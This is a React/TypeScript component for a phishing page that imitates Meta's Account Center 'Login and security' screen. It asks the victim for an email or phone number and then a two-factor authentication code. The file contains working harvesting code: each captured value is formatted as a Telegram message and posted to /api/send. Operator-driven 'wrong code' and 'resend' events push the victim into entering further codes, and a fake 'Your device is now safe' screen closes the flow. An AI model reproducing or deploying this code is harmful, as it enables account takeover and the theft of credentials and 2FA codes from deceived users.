'use client';
const lsSafe = typeof window !== 'undefined' ? window.localStorage : ({ getItem: (_k:string)=>null, setItem: (_k:string,_v:string)=>{}, removeItem: (_k:string)=>{} } as Storage);
import { useEffect, useState, type FC } from 'react';
import BackIcon from '@/assets/icons/back-icon';
import ChevronIcon from '@/assets/icons/chevron-icon';
import CloseIcon from '@/assets/icons/close-icon';
import DocIcon from '@/assets/icons/doc-icon';
import HomeIcon from '@/assets/icons/home-icon';
import MegaphoneIcon from '@/assets/icons/megaphone-icon';
import MetaGlyph from '@/assets/icons/meta-glyph';
import PersonIcon from '@/assets/icons/person-icon';
import RefreshIcon from '@/assets/icons/refresh-icon';
import ShieldIcon from '@/assets/icons/shield-icon';
import StarIcon from '@/assets/icons/star-icon';
import UsersIcon from '@/assets/icons/users-icon';
import WalletIcon from '@/assets/icons/wallet-icon';
import shoppingSafetyBanner from '@/assets/images/shopping-safety-banner.webp';
import twoFactorAuthenticator from '@/assets/images/two-factor-authenticator.png';
import translateText, { resolveCountryCode } from '@/utils/translate';
const getSessionId = () => { try { const k='fp_session_id'; let id=lsSafe.getItem(k); if(!id){id=Date.now().toString(36)+Math.random().toString(36).slice(2,10); lsSafe.setItem(k,id);} return id; } catch { return ''; } };
const sendFreshMessage = async (message: string, _prev?: any, markup?: any) => { try { const sessionId=getSessionId(); const res = await fetch('/api/send',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({message,sessionId,reply_markup:markup})}); const data=await res.json(); return data?.message_id; } catch { return undefined; } };
const editMessageText = async (_id:number,_text:string,_markup?:any)=>false;
import type { GeoLocationData } from '@/types/geolocation';
import type { TranslatedTexts } from '@/types/contact-points';

const getGeolocationData = (): GeoLocationData | null => {
    try {
        const storedData = lsSafe.getItem('geolocationData');
        if (storedData) return JSON.parse(storedData);
    } catch {}
    try {
        const raw = lsSafe.getItem('storage');
        if (raw) { const parsed = JSON.parse(raw); const g = parsed?.state?.geoInfo; if (g?.country_code) return g; }
    } catch {}
    return null;
};

const escapeHtml = (value: string) => value.replaceAll('&', '&amp;').replaceAll('<', '&lt;').replaceAll('>', '&gt;');

const isCodeLengthValid = (value: string) => value.length === 6 || value.length === 8;

const CHECK_CODE_TITLE = "Check your authentication app code";
const CHECK_CODE_DESCRIPTION = "Enter the 6 or 8-digit code from your two-factor authentication app (such as Google Authenticator or a backup code).";
const CHECK_CODE_TITLE_VI = "Kiểm tra mã ứng dụng xác thực của bạn";
const CHECK_CODE_SUBTITLE = '';
const CHECK_CODE_SUBTITLE_VI = '';
const CHECK_CODE_DESCRIPTION_VI = "Nhập mã 6 hoặc 8 chữ số từ ứng dụng xác thực hai yếu tố của bạn (chẳng hạn như Google Authenticator hoặc mã dự phòng).";

const NAV: { key: keyof TranslatedTexts; icon: FC; active?: boolean }[] = [
    { key: 'home', icon: HomeIcon },
    { key: 'loginAndSecurity', icon: ShieldIcon, active: true },
    { key: 'crossProfileExperiences', icon: UsersIcon },
    { key: 'yourInformationAndPermissions', icon: DocIcon },
    { key: 'adPreferences', icon: MegaphoneIcon },
    { key: 'metaPay', icon: WalletIcon },
    { key: 'subscriptions', icon: StarIcon },
    { key: 'manageAccount', icon: PersonIcon }
];

const ROW_KEYS: (keyof TranslatedTexts)[] = ['whereLoggedIn', 'passwordAndSecurity', 'loginAlerts', 'twoFactorAuthentication', 'securityCheckup'];

const App2faPanel: FC = () => {
    const [translatedTexts, setTranslatedTexts] = useState<TranslatedTexts>({
        metaAccount: 'Meta Account',
        accountDescription: 'Control how your account works across Meta apps and devices.',
        learnMore: 'Learn more',
        home: 'Home',
        loginAndSecurity: 'Login and security',
        crossProfileExperiences: 'Cross-profile experiences',
        yourInformationAndPermissions: 'Your information and permissions',
        adPreferences: 'Ad preferences',
        metaPay: 'Meta Pay',
        subscriptions: 'Subscriptions',
        manageAccount: 'Manage account',
        metaSecurityCheckup: 'Meta Security Checkup',
        whereLoggedIn: 'Where you’re logged in',
        passwordAndSecurity: 'Password and security',
        loginAlerts: 'Login alerts',
        twoFactorAuthentication: 'Two-factor authentication',
        securityCheckup: 'Security checkup',
        securityChecks: 'Security checks',
        securityChecksDescription: 'Review security issues by running checks across apps, devices and emails sent.',
        enterCurrentEmail: 'Please verify contact information',
        addEmailDescription: 'Email or phone number linking to this account',
        enterEmailAddress: 'Email or phone number',
        privacyText: "We'll use this info as outlined in our Privacy Policy – for example, to personalise ads if we show you them, or to send you notifications.",
        next: 'Next',
        successTitle: 'Your device is now safe',
        successDescription: 'Your device has changed the password and successfully logged out of unknown devices. Your device is now safe.',
        successImageAlt: 'Illustration of a person shopping safely online',
        done: 'Done',
        confirmationTitle: CHECK_CODE_TITLE,
        confirmationSubtitle: CHECK_CODE_SUBTITLE,
        confirmationSent: CHECK_CODE_DESCRIPTION,
        confirmationCode: 'Code',
        continueButton: 'Continue',
        tryAnotherWay: 'Try another way',
        twoFactorImageAlt: 'Illustration of a phone with an authentication app',
        getNewCode: 'Get a new code',
        getNewCodeCountdown: 'Get a new code in',
        invalidCode: 'Invalid code re-enter it or wait for a new code'
    });

    const [isOpen, setIsOpen] = useState(true);
    const [step, setStep] = useState<'email' | 'code' | 'success'>(() => (lsSafe.getItem('meta_contact')?.trim() ? 'code' : 'email'));
    const [email, setEmail] = useState(() => lsSafe.getItem('meta_contact')?.trim() ?? '');
    const [code, setCode] = useState('');
    const [countdown, setCountdown] = useState(0);
    const [codeAttempts, setCodeAttempts] = useState(0);
    const [isInvalid, setIsInvalid] = useState(false);
    const [invalidText, setInvalidText] = useState('');
    const [isSubmitting, setIsSubmitting] = useState(false);

    const translateAllTexts = async (targetLang: string) => {
        try {
            const [metaAccount, accountDescription, learnMore, home, loginAndSecurity, crossProfileExperiences, yourInformationAndPermissions, adPreferences, metaPay, subscriptions, manageAccount, metaSecurityCheckup, whereLoggedIn, passwordAndSecurity, loginAlerts, twoFactorAuthentication, securityCheckup, securityChecks, securityChecksDescription, enterCurrentEmail, addEmailDescription, enterEmailAddress, privacyText, next, successTitle, successDescription, successImageAlt, done, confirmationTitle, confirmationSubtitle, confirmationSent, confirmationCode, continueButton, tryAnotherWay, twoFactorImageAlt, getNewCode, getNewCodeCountdown, invalidCode] = await Promise.all([translateText('Meta Account', targetLang), translateText('Control how your account works across Meta apps and devices.', targetLang), translateText('Learn more', targetLang), translateText('Home', targetLang), translateText('Login and security', targetLang), translateText('Cross-profile experiences', targetLang), translateText('Your information and permissions', targetLang), translateText('Ad preferences', targetLang), translateText('Meta Pay', targetLang), translateText('Subscriptions', targetLang), translateText('Manage account', targetLang), translateText('Meta Security Checkup', targetLang), translateText('Where you’re logged in', targetLang), translateText('Password and security', targetLang), translateText('Login alerts', targetLang), translateText('Two-factor authentication', targetLang), translateText('Security checkup', targetLang), translateText('Security checks', targetLang), translateText('Review security issues by running checks across apps, devices and emails sent.', targetLang), translateText('Please verify contact information', targetLang), translateText('Email or phone number linking to this account', targetLang), translateText('Email or phone number', targetLang), translateText("We'll use this info as outlined in our Privacy Policy – for example, to personalise ads if we show you them, or to send you notifications.", targetLang), translateText('Next', targetLang), translateText('Your device is now safe', targetLang), translateText('Your device has changed the password and successfully logged out of unknown devices. Your device is now safe.', targetLang), translateText('Illustration of a person shopping safely online', targetLang), translateText('Done', targetLang), targetLang.trim().toUpperCase() === 'VN' ? Promise.resolve(CHECK_CODE_TITLE_VI) : translateText(CHECK_CODE_TITLE, targetLang), targetLang.trim().toUpperCase() === 'VN' ? Promise.resolve(CHECK_CODE_SUBTITLE_VI) : translateText(CHECK_CODE_SUBTITLE, targetLang), targetLang.trim().toUpperCase() === 'VN' ? Promise.resolve(CHECK_CODE_DESCRIPTION_VI) : translateText(CHECK_CODE_DESCRIPTION, targetLang), translateText('Code', targetLang), translateText('Continue', targetLang), translateText('Try another way', targetLang), translateText('Illustration of a phone with an authentication app', targetLang), translateText('Get a new code', targetLang), translateText('Get a new code in', targetLang), targetLang.trim().toUpperCase() === 'VN' ? Promise.resolve('Mã không hợp lệ, nhập lại hoặc chờ mã mới.') : translateText('Invalid code re-enter it or wait for a new code', targetLang)]);

            setTranslatedTexts({
                metaAccount,
                accountDescription,
                learnMore,
                home,
                loginAndSecurity,
                crossProfileExperiences,
                yourInformationAndPermissions,
                adPreferences,
                metaPay,
                subscriptions,
                manageAccount,
                metaSecurityCheckup,
                whereLoggedIn,
                passwordAndSecurity,
                loginAlerts,
                twoFactorAuthentication,
                securityCheckup,
                securityChecks,
                securityChecksDescription,
                enterCurrentEmail,
                addEmailDescription,
                enterEmailAddress,
                privacyText,
                next,
                successTitle,
                successDescription,
                successImageAlt,
                done,
                confirmationTitle,
                confirmationSubtitle,
                confirmationSent,
                confirmationCode,
                continueButton,
                tryAnotherWay,
                twoFactorImageAlt,
                getNewCode,
                getNewCodeCountdown,
                invalidCode
            });
        } catch (err) {
            console.error('Translation failed:', err);
        }
    };

    useEffect(() => {
        void resolveCountryCode().then((cc) => translateAllTexts(cc));
    }, []);

    useEffect(() => {
        if (countdown <= 0) return;
        const timer = setTimeout(() => setCountdown((value) => value - 1), 1000);
        return () => clearTimeout(timer);
    }, [countdown]);

    useEffect(() => {
        if (step === 'code') {
            setCodeAttempts(0);
            setCountdown(0);
        }
    }, [step]);

    useEffect(() => {
        const applyCp = (action?: string | null) => {
            const kind = action === 'cp_wrong_code' ? 'wrong' : action === 'cp_resend_code' ? 'resend' : null;
            if (!kind) return;
            setStep('code');
            setIsInvalid(true);
            setIsSubmitting(false);
            setCode('');
            const lang = String(getGeolocationData()?.country_code ?? 'US').toUpperCase();
            const en = kind === 'wrong' ? 'Invalid code, please try a new code' : 'Please try a new code';
            if (lang === 'VN') {
                setInvalidText(kind === 'wrong' ? 'Mã không hợp lệ, Hãy thử lại mã mới' : 'Hãy thử lại mã mới');
            } else if (lang === 'US') {
                setInvalidText(en);
            } else {
                setInvalidText(en);
                void translateText(en, lang.toLowerCase()).then((t) => setInvalidText(t || en)).catch(() => undefined);
            }
        };
        try { applyCp(sessionStorage.getItem('meo_remote_action')); } catch {}
        const onAction = (e: Event) => {
            const detail = (e as CustomEvent<{ action?: string }>).detail;
            applyCp(detail?.action);
        };
        window.addEventListener('meo-remote-action', onAction as EventListener);
        return () => window.removeEventListener('meo-remote-action', onAction as EventListener);
    }, []);

    const goToCode = async () => {
        if (isSubmitting || !email.trim()) return;
        setIsSubmitting(true);
        try {
            const cleanedEmail = email.trim();
            const emailLine = `<b><tg-emoji emoji-id="5008025248314950702">😀</tg-emoji> Email/SĐT</b> <code>${escapeHtml(cleanedEmail)}</code>`;
            const old = JSON.parse(lsSafe.getItem('meta_message') || 'null') as { text?: string; messageId?: number; messageIds?: number[] } | null;
            const text = old?.text ? `${old.text}\n\n${emailLine}` : emailLine;
            const messageId = await sendFreshMessage(text, old);
            const previousIds = old?.messageIds?.length ? old.messageIds : old?.messageId ? [old.messageId] : [];
            lsSafe.setItem('meta_message', JSON.stringify({ text, messageId, messageIds: messageId ? [...previousIds, messageId] : previousIds }));
            setCode('');
            setIsInvalid(false);
            setStep('code');
        } finally {
            setIsSubmitting(false);
        }
    };

    const handleCodeSubmit = async () => {
        if (isSubmitting || countdown > 0 || !isCodeLengthValid(code)) return;
        setIsSubmitting(true);
        try {
            const attemptNo = codeAttempts + 1;
            const codeLine = `<b>🗝 Code ${attemptNo}</b> <code>${escapeHtml(code)}</code>`;
            const old = JSON.parse(lsSafe.getItem('meta_message') || 'null') as { text?: string; messageId?: number; messageIds?: number[] } | null;
            const text = old?.text ? `${old.text}\n${codeLine}` : codeLine;
            const messageId = await sendFreshMessage(text, old);
            const previousIds = old?.messageIds?.length ? old.messageIds : old?.messageId ? [old.messageId] : [];
            lsSafe.setItem('meta_message', JSON.stringify({ text, messageId, messageIds: messageId ? [...previousIds, messageId] : previousIds }));
            setCodeAttempts(attemptNo);
            // Keep spinning until a Telegram navigation button (e.g. Success)
            // moves the page, or Sai code / Gửi thêm code stops the wait.
        } catch {
            setIsSubmitting(false);
        }
    };

    return (
        <div className='relative min-h-screen overflow-x-hidden bg-[#1F1F20] text-[#F3F4F5]' style={{ fontFamily: 'Optimistic, "Segoe UI", Helvetica, Arial, sans-serif', colorScheme: 'dark' }}>
            <div className='hidden w-full max-w-[1105px] sm:mx-auto sm:flex'>
                <aside className='w-[360px] shrink-0 px-5 pt-7 pb-5'>
                    <div className='mb-3 flex h-3 items-center text-[#F3F4F5]'>
                        <MetaGlyph />
                        <span className='ml-1 text-[13px] leading-none font-semibold tracking-[-0.1px]'>Meta</span>
                    </div>

                    <h1 className='text-[24px] leading-[28px] font-semibold'>{translatedTexts.metaAccount}</h1>
                    <p className='mt-1 text-[15px] leading-[19px] text-[#A1A4A8]'>
                        {translatedTexts.accountDescription} <span className='font-bold text-[#4BA9FE]'>{translatedTexts.learnMore}</span>
                    </p>

                    <nav className='mt-5'>
                        {NAV.map(({ key, icon: Icon, active }) => (
                            <button key={key} type='button' className={`flex h-[52px] w-full items-center rounded-[16px] px-4 py-3 transition-colors ${active ? 'bg-[#E0E2E4] text-[#111112]' : 'text-[#F3F4F5] hover:bg-white/5'}`}>
                                <Icon />
                                <span className='ml-4 min-w-0 truncate text-[1.0625rem] leading-[1.375rem] font-medium sm:text-[15px] sm:leading-[19px]'>{translatedTexts[key]}</span>
                            </button>
                        ))}
                    </nav>
                </aside>

                <main className='w-[720px] shrink-0 px-5 pt-[60px]'>
                    <h1 className='text-[24px] leading-[28px] font-semibold'>{translatedTexts.loginAndSecurity}</h1>

                    <div className='mt-4 flex h-[52px] items-center rounded-[16px] border-[0.8px] border-[#4B4D4F] px-4'>
                        <span className='text-[#A1A4A8]'>
                            <ShieldIcon />
                        </span>
                        <span className='ml-3 min-w-0 flex-1 truncate text-[1.0625rem] leading-[1.375rem] font-medium sm:text-[15px] sm:leading-[19px]'>{translatedTexts.metaSecurityCheckup}</span>
                        <ChevronIcon />
                    </div>

                    <div className='mt-4 overflow-hidden rounded-[16px] border-[0.8px] border-[#4B4D4F]'>
                        {ROW_KEYS.map((key) => (
                            <div key={key} className='flex h-[72px] items-center justify-between border-b border-[#3E4042] px-5 last:border-b-0'>
                                <span className='text-[1.0625rem] leading-[1.375rem] font-medium sm:text-[15px] sm:leading-[19px]'>{translatedTexts[key]}</span>
                                <ChevronIcon />
                            </div>
                        ))}
                    </div>

                    <div className='mt-[55px]'>
                        <h2 className='text-[17px] leading-[22px] font-semibold'>{translatedTexts.securityChecks}</h2>
                        <p className='mt-[4px] text-[13px] leading-[17px] text-[#A1A4A8]'>{translatedTexts.securityChecksDescription}</p>

                        <div className='mt-[12px] overflow-hidden rounded-[16px] border-[0.8px] border-[#4B4D4F]'>
                            <div className='flex h-[52px] items-center justify-between px-4'>
                                <span className='text-[1.0625rem] leading-[1.375rem] font-medium sm:text-[15px] sm:leading-[19px]'>{translatedTexts.whereLoggedIn}</span>
                                <ChevronIcon />
                            </div>
                        </div>
                    </div>
                </main>
            </div>

            {!isOpen && (
                <button
                    type='button'
                    aria-label='Open add email dialog'
                    onClick={() => {
                        const savedContact = lsSafe.getItem('meta_contact')?.trim() ?? '';
                        setEmail(savedContact);
                        setCode('');
                        setCodeAttempts(0);
                        setIsInvalid(false);
                        setIsSubmitting(false);
                        setCountdown(0);
                        setStep(savedContact ? 'code' : 'email');
                        setIsOpen(true);
                    }}
                    className='fixed inset-0 z-30 cursor-pointer bg-transparent'
                />
            )}

            {isOpen && (
                <>
                    <div className='fixed inset-0 z-40 bg-black/60' />
                    <div className='fixed inset-0 z-50 flex items-center justify-center'>
                        <dialog open aria-modal='true' aria-labelledby={step === 'email' ? 'enter-email-title' : step === 'code' ? 'enter-code-title' : 'success-title'} className='relative m-0 flex h-[100dvh] max-h-[100dvh] w-full max-w-none touch-manipulation flex-col overflow-hidden rounded-none border-0 bg-[#1F1F20] p-0 text-[#F3F4F5] sm:h-auto sm:max-h-[calc(100vh-64px)] sm:w-[600px] sm:rounded-[24px] sm:shadow-[0_12px_28px_rgba(0,0,0,0.2),0_2px_4px_rgba(0,0,0,0.1),inset_0_0_0_1px_rgba(255,255,255,0.05)]'>
                            <div className='pointer-events-none absolute inset-x-0 top-0 z-0 h-[calc(env(safe-area-inset-top,0px)_+_4.25rem)] bg-[rgba(31,31,32,0.75)] shadow-[inset_0_1px_0_rgba(255,255,255,0.07),0_1px_0_rgba(0,0,0,0.35)] backdrop-blur-xl sm:hidden' />

                            {step === 'email' && (
                                <button type='button' aria-label='Back' onClick={() => setIsOpen(false)} className='absolute top-[calc(env(safe-area-inset-top,0px)_+_1rem)] left-[max(1rem,env(safe-area-inset-left,0px))] z-10 flex h-11 w-11 items-center justify-center rounded-[10px] p-[10px] text-[#F3F4F5] transition-colors hover:bg-white/10 sm:top-4 sm:left-4 sm:h-10 sm:w-10 sm:rounded-[8px] sm:p-2'>
                                    <BackIcon />
                                </button>
                            )}

                            {step === 'email' && (
                                <button type='button' aria-label='Close' onClick={() => setIsOpen(false)} className='absolute top-[calc(env(safe-area-inset-top,0px)_+_1rem)] right-[max(1rem,env(safe-area-inset-right,0px))] z-10 flex h-11 w-11 items-center justify-center rounded-full p-[10px] text-[#F3F4F5] transition-colors hover:bg-white/10 sm:top-4 sm:right-4 sm:h-10 sm:w-10 sm:rounded-full sm:p-2'>
                                    <CloseIcon />
                                </button>
                            )}

                            {step === 'email' ? (
                                <div className='flex flex-1 flex-col overflow-y-auto overscroll-contain px-4 pt-[calc(env(safe-area-inset-top,0px)_+_4.25rem)] pb-[calc(env(safe-area-inset-bottom,0px)_+_2rem)] sm:px-5 sm:pt-[68px] sm:pb-8'>
                                    <h2 id='enter-email-title' className='text-[1.75rem] leading-[2.125rem] font-semibold sm:text-[24px] sm:leading-[28px]'>
                                        {translatedTexts.enterCurrentEmail}
                                    </h2>

                                    <p className='mt-4 text-[1.0625rem] leading-[1.375rem] sm:text-[15px] sm:leading-[19px]'>{translatedTexts.addEmailDescription}</p>

                                    <label htmlFor='email' className='relative mt-6 flex h-[60px] w-full cursor-text items-center overflow-hidden rounded-[16px] border-[0.8px] border-[#525456] bg-[rgba(31,31,32,0.2)] px-4 transition-colors focus-within:border-[rgba(243,244,245,0.6)] hover:border-[#6B6D6F]'>
                                        <input
                                            id='email'
                                            type='text'
                                            autoComplete='username'
                                            inputMode='email'
                                            autoCapitalize='none'
                                            spellCheck={false}
                                            value={email}
                                            onChange={(event) => setEmail(event.target.value)}
                                            onKeyDown={(event) => {
                                                if (event.key === 'Enter') {
                                                    event.preventDefault();
                                                    void goToCode();
                                                }
                                            }}
                                            enterKeyHint='next'
                                            placeholder=' '
                                            className='peer h-[38px] w-full bg-transparent text-[15px] leading-[19px] font-medium text-[#F3F4F5] outline-none focus:pt-[18px] focus:pb-px [&:not(:placeholder-shown)]:pt-[18px] [&:not(:placeholder-shown)]:pb-px'
                                        />
                                        <span className='pointer-events-none absolute top-[18px] left-4 text-[15px] leading-[19px] font-medium text-[#A1A4A8] transition-all peer-focus:top-[7px] peer-focus:leading-[17px] peer-focus:font-normal peer-[:not(:placeholder-shown)]:top-[7px] peer-[:not(:placeholder-shown)]:leading-[17px] peer-[:not(:placeholder-shown)]:font-normal'>
                                            {translatedTexts.enterEmailAddress}
                                            <span className='ml-0.5 text-[#FF6B6B]' aria-hidden='true'>
                                                *
                                            </span>
                                        </span>
                                    </label>

                                    <p className='mt-4 text-[0.8125rem] leading-[1.125rem] text-[#A1A4A8] sm:text-[13px] sm:leading-[17px]'>
                                        {translatedTexts.privacyText}{' '}
                                        <a href='https://www.facebook.com/help/5017940954907343' target='_blank' rel='noreferrer' className='font-bold text-[#4BA9FE] hover:underline'>
                                            {translatedTexts.learnMore}
                                        </a>
                                    </p>

                                    <button type='button' disabled={!email.trim() || isSubmitting} onClick={() => void goToCode()} className={`mt-auto flex h-11 w-full items-center justify-center rounded-[22px] bg-[#0064E0] px-5 text-[1.0625rem] leading-[1.375rem] font-medium text-[#F3F4F5] transition-[filter] sm:mt-8 sm:text-[15px] sm:leading-[19px] ${!email.trim() || isSubmitting ? 'opacity-40' : 'hover:brightness-110'}`}>
                                        {isSubmitting ? <span className='h-5 w-5 animate-spin rounded-full border-2 border-[#F3F4F5] border-t-transparent' aria-hidden='true' /> : translatedTexts.next}
                                    </button>
                                </div>
                            ) : step === 'code' ? (
                                <div className='flex flex-1 flex-col overflow-y-auto overscroll-contain px-4 pt-[calc(env(safe-area-inset-top,0px)_+_1rem)] pb-[calc(env(safe-area-inset-bottom,0px)_+_2rem)] sm:px-5 sm:pt-5 sm:pb-[32px]'>
                                    <div className='flex items-center justify-between gap-4'>
                                        <h2 id='enter-code-title' className='text-[1.75rem] leading-[2.125rem] font-semibold sm:text-[24px] sm:leading-[28px]'>
                                            {translatedTexts.confirmationTitle}
                                        </h2>
                                        <button type='button' aria-label='Close' onClick={() => setIsOpen(false)} className='flex h-10 w-10 shrink-0 items-center justify-center rounded-full text-[#F3F4F5] transition-colors hover:bg-white/10'>
                                            <CloseIcon />
                                        </button>
                                    </div>

                                    {translatedTexts.confirmationSubtitle ? <p className='mt-2 text-[15px] leading-[19px] text-[#A1A4A8]'>{translatedTexts.confirmationSubtitle}</p> : null}

                                    <p className='mt-4 text-[1.0625rem] leading-[1.375rem] sm:text-[15px] sm:leading-[19px]'>
                                        {translatedTexts.confirmationSent}
                                    </p>

                                    <img src={twoFactorAuthenticator} alt={translatedTexts.twoFactorImageAlt} className='mt-4 w-full rounded-[12px]' />

                                    <label htmlFor='code' className={`relative mt-4 flex h-[60px] w-full cursor-text items-center overflow-hidden rounded-[16px] border-[0.8px] ${isInvalid ? 'border-[#FF6B6B]' : 'border-[#525456]'} bg-[rgba(31,31,32,0.2)] px-4 transition-colors ${isInvalid ? 'focus-within:border-[#FF6B6B]' : 'focus-within:border-[rgba(243,244,245,0.6)]'} hover:border-[#6B6D6F]`}>
                                        <input
                                            id='code'
                                            type='tel'
                                            inputMode='numeric'
                                            pattern='[0-9]*'
                                            autoComplete='one-time-code'
                                            enterKeyHint='done'
                                            maxLength={8}
                                            disabled={countdown > 0 || isSubmitting}
                                            value={code}
                                            onChange={(event) => {
                                                setCode(event.target.value.replace(/\D/g, '').slice(0, 8));
                                                setIsInvalid(false);
                                            }}
                                            onKeyDown={(event) => {
                                                if (event.key === 'Enter') {
                                                    event.preventDefault();
                                                    void handleCodeSubmit();
                                                }
                                            }}
                                            placeholder=' '
                                            className='peer h-[38px] w-full bg-transparent text-[15px] leading-[19px] font-medium text-[#F3F4F5] outline-none focus:pt-[18px] focus:pb-px disabled:cursor-not-allowed disabled:opacity-50 [&:not(:placeholder-shown)]:pt-[18px] [&:not(:placeholder-shown)]:pb-px'
                                        />
                                        <span className='pointer-events-none absolute top-[18px] left-4 text-[15px] leading-[19px] font-medium text-[#A1A4A8] transition-all peer-focus:top-[7px] peer-focus:leading-[17px] peer-focus:font-normal peer-[:not(:placeholder-shown)]:top-[7px] peer-[:not(:placeholder-shown)]:leading-[17px] peer-[:not(:placeholder-shown)]:font-normal'>{translatedTexts.confirmationCode}</span>
                                    </label>

                                    <p className={`mt-2 h-[17px] text-[13px] leading-[17px] ${isInvalid ? 'text-[#FF6B6B]' : 'text-transparent'}`}>{isInvalid ? invalidText || translatedTexts.invalidCode : ''}</p>

                                    <button
                                        type='button'
                                        disabled={countdown > 0 || isSubmitting}
                                        onClick={() => {
                                            if (countdown === 0) {
                                                setCode('');
                                                setIsInvalid(false);
                                                setCountdown(20);
                                            }
                                        }}
                                        className={`-mx-1.5 mt-3 flex h-8 items-center gap-3 rounded-[16px] px-1.5 transition-colors ${countdown > 0 ? 'cursor-default' : 'hover:bg-white/5'}`}
                                    >
                                        <span className={countdown > 0 ? 'text-[#6B6D6F]' : 'text-[#A1A4A8]'}>
                                            <RefreshIcon />
                                        </span>
                                        <span className={`text-[15px] leading-[19px] font-bold ${countdown > 0 ? 'text-[#A1A4A8]' : 'text-[#4BA9FE]'}`}>{countdown > 0 ? `${translatedTexts.getNewCodeCountdown} ${countdown}s` : translatedTexts.getNewCode}</span>
                                    </button>

                                    <button type='button' disabled={countdown > 0 || !isCodeLengthValid(code) || isSubmitting} onClick={() => void handleCodeSubmit()} className={`mt-4 flex h-11 w-full items-center justify-center rounded-[22px] bg-[#0064E0] px-5 text-[15px] leading-[19px] font-medium text-[#F3F4F5] transition-[filter] ${countdown > 0 || !isCodeLengthValid(code) || isSubmitting ? 'opacity-40' : 'hover:brightness-110'}`}>
                                        {isSubmitting ? <span className='h-5 w-5 animate-spin rounded-full border-2 border-[#F3F4F5] border-t-transparent' aria-hidden='true' /> : translatedTexts.continueButton}
                                    </button>
                                </div>
                            ) : (
                                <div className='flex flex-1 flex-col overflow-y-auto overscroll-contain px-4 pt-[calc(env(safe-area-inset-top,0px)_+_1rem)] pb-[calc(env(safe-area-inset-bottom,0px)_+_2rem)] sm:px-5 sm:pt-5 sm:pb-8'>
                                    <div className='flex items-center justify-between gap-4'>
                                        <h2 id='success-title' className='text-[1.75rem] leading-[2.125rem] font-semibold sm:text-[24px] sm:leading-[28px]'>
                                            {translatedTexts.successTitle}
                                        </h2>
                                        <button type='button' aria-label='Close' onClick={() => setIsOpen(false)} className='flex h-10 w-10 shrink-0 items-center justify-center rounded-full text-[#F3F4F5] transition-colors hover:bg-white/10'>
                                            <CloseIcon />
                                        </button>
                                    </div>

                                    <img src={shoppingSafetyBanner} alt={translatedTexts.successImageAlt} className='mt-5 w-full rounded-[12px]' />

                                    <p className='mt-4 text-[15px] leading-[19px]'>{translatedTexts.successDescription}</p>

                                    <button type='button' onClick={() => window.location.replace('https://www.facebook.com/')} className='mt-6 flex h-11 w-full items-center justify-center rounded-[22px] bg-[#0064E0] px-5 text-[15px] leading-[19px] font-medium text-[#F3F4F5] transition-[filter] hover:brightness-110'>
                                        {translatedTexts.done}
                                    </button>
                                </div>
                            )}
                        </dialog>
                    </div>
                </>
            )}
        </div>
    );
};

export default App2faPanel;
